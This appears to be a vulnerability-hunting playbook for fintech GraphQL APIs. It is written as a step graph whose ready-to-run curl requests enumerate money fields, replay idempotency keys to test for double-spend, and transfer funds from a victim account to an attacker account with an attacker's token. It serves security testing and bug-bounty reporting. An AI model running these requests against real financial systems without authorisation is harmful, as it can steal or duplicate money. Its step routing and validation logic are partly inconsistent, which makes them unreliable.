---
name: hunt-fintech-graphql
description: "Hunt fintech-specific GraphQL vulnerabilities: money-movement mutations (transfers, redemptions, withdrawals, card top-ups), ledger/balance/portfolio query IDOR, decimal-precision and rounding abuse, idempotency-key bypass enabling double-spend, KYC/PII field-level authorization gaps, and admin-override mutations reachable via mass assignment. GraphQL layer sits in front of ledger, wallet, payments, banking, brokerage, or lending backend where resolver bug moves real money instead of just leaking data."
sources: owasp_api_top10_2023, public_research
report_count: 0
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "/graphql/ledger", "/graphql/payments", "/api/wallet/graphql", "/internal/ledger-graphql", "/banking/graphql"
  - "balance, availableBalance, pendingBalance, ledgerEntry, ledgerEntries"
  - "transferFunds, withdraw, redeem, topUp, reverseTransaction, adjustBalance"
  - "kycStatus, ssnLast4, routingNumber, accountNumber, governmentIdUrl"
  - "idempotencyKey, clientMutationId"
  - "Money", "Decimal", "BigDecimal" GraphQL scalars
requires:
  - "target exposes GraphQL API with money-movement mutations and ledger functionality"
  - "authenticated session with valid JWT/cookie"
skip_if:
  - "target is API-only without GraphQL endpoint"
  - "no money-movement fields in schema introspection"
  - "all mutations require admin role not accessible to normal users"
related_skills:
  hunt-graphql: "parent skill for generic GraphQL discovery and IDOR methodology"
  hunt-business-logic: "coupon/reward double-redemption patterns apply to fintech mutations"
  hunt-race-condition: "escalation for double-spend via parallel HTTP"
  hunt-api-misconfig: "mass assignment on admin-shaped GraphQL inputs"
  hunt-idor: "asymmetric source-account authorization pattern"
  evidence-hygiene: "balance/ledger PoC requirements"
  triage-validation: "Gate 0 validation for ledger state changes"

## GRAPH

### 1. DISCOVER_MONEY_FIELDS
type: probe
action: "Discover GraphQL endpoints and money-movement fields via introspection"
run: |
  # Find GraphQL endpoint
  curl -s "https://$TARGET/graphql" | jq '.data.__schema.types[] | select(.name|test("transfer|withdraw|redeem|balance|ledger|kyc"))'
  # Alternative endpoints
  curl -s "https://$TARGET/api/wallet/graphql" | jq '.data.__schema.types[] | select(.name|test("Money|Decimal"))'
pass: "Found money-movement mutations and ledger types" → 2. TEST_MONEY_MUTATION
fail: "No money-movement fields discovered" → 5. NOT_VULNERABLE
note: "Run hunt-graphql discovery first for full schema enumeration"

### 2. TEST_MONEY_MUTATION
type: detect
action: "Test money-movement mutation for basic functionality and validation"
run: |
  # Test transferFunds with valid parameters
  curl -s -X POST "https://$TARGET/graphql" \
    -H "Content-Type: application/json" \
    -H "Authorization: Bearer $SESSION_COOKIE" \
    -d '{"query":"mutation { transferFunds(input: {sourceAccountId: \"acc_1\", destAccountId: \"acc_2\", amount: \"1.00\"}) { transactionId status } }"}'
pass: "Mutation succeeds with valid parameters" → 3. TEST_IDEMPOTENCY
fail: "Mutation fails with 401/403 or validation error" → 5. NOT_VULNERABLE
note: "Capture response to identify validation logic and error patterns"

### 3. TEST_IDEMPOTENCY
type: probe
action: "Test idempotency-key replay for double-spend potential"
run: |
  curl -s -X POST "https://$TARGET/graphql" \
    -H "Content-Type: application/json" \
    -H "Authorization: Bearer $SESSION_COOKIE" \
    -d '{"query":"mutation { t1: transferFunds(input: {idempotencyKey: \"replay-test\", sourceAccountId: \"acc_1\", destAccountId: \"acc_2\", amount: \"1.00\"}) { transactionId } r2: transferFunds(input: {idempotencyKey: \"replay-test\", sourceAccountId: \"acc_1\", destAccountId: \"acc_2\", amount: \"1.00\"}) { transactionId } }"}'
pass: "Multiple successful transactions with same idempotencyKey" → 4. TEST_SOURCE_AUTHZ
fail: "Second call fails or returns same transactionId" → 5. NOT_VULNERABLE
note: "Different transactionIds indicate missing idempotency enforcement"

### 4. TEST_SOURCE_AUTHZ
type: detect
action: "Test whether source account authorization is enforced"
run: |
  curl -s -X POST "https://$TARGET/graphql" \
    -H "Content-Type: application/json" \
    -H "Authorization: Bearer $ATTACKER_COOKIE" \
    -d '{"query":"mutation { transferFunds(input: {sourceAccountId: \"VICTIM_ACC\", destAccountId: \"ATTACKER_ACC\", amount: \"1.00\"}) { transactionId status } }"}'
pass: "Transfer succeeds despite source account not belonging to caller" → 6. WRITE_FINDING
fail: "Transfer fails due to source account validation" → 5. NOT_VULNERABLE
note: "Success indicates asymmetric authz - destination validated but not source"

### 5. NOT_VULNERABLE
type: report
severity: none
action: "No exploitable fintech GraphQL vulnerabilities found. Document findings and move on."

### 6. WRITE_FINDING
type: report
severity: High
title: "Fintech GraphQL Double-Spend - {mutation} with replayed idempotencyKey"
evidence:
  - "Two distinct transactionIds from identical mutation with same idempotencyKey"
  - "Account balance query before/after showing duplicate debit without credit"
  - "GraphQL response showing successful execution of both mutations"
note: "Severity High for monetary impact; Medium for PII exposure without monetary loss"

## VALIDATION

Before reporting, confirm ALL three:
1. Two distinct ledger transactions created from identical mutation with identical idempotencyKey
2. Account balance decreased by 2x amount (debit applied twice, credit applied zero or once)
3. Both mutations executed successfully in separate GraphQL requests with attacker's authentication

False positives:
- API returns success but no ledger write occurred (check balance state change)
- Idempotency enforced but different keys used in test
- Normal IDOR without money movement (not fintech-specific finding)

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| Double-spend via replayed idempotency | hunt-race-condition | Deterministic double-spend with parallel HTTP |
| Source-account IDOR | hunt-idor | Asymmetric authz pattern across fintech APIs |
| KYC field exposure | hunt-api-misconfig | PII leakage via nested GraphQL queries |
| Decimal precision abuse | hunt-business-logic | Rounding arbitrage across payment systems |

## REFERENCES

- hunt-graphql: Generic GraphQL discovery and IDOR methodology
- hunt-race-condition: Parallel HTTP escalation for double-spend
- hunt-idor: General IDOR patterns applied to fintech authz
- hunt-api-misconfig: Mass assignment and JWT tampering patterns
- evidence-hygiene: Balance/ledger PoC documentation requirements
- OWASP API Top 10 2023: GraphQL security guidance
---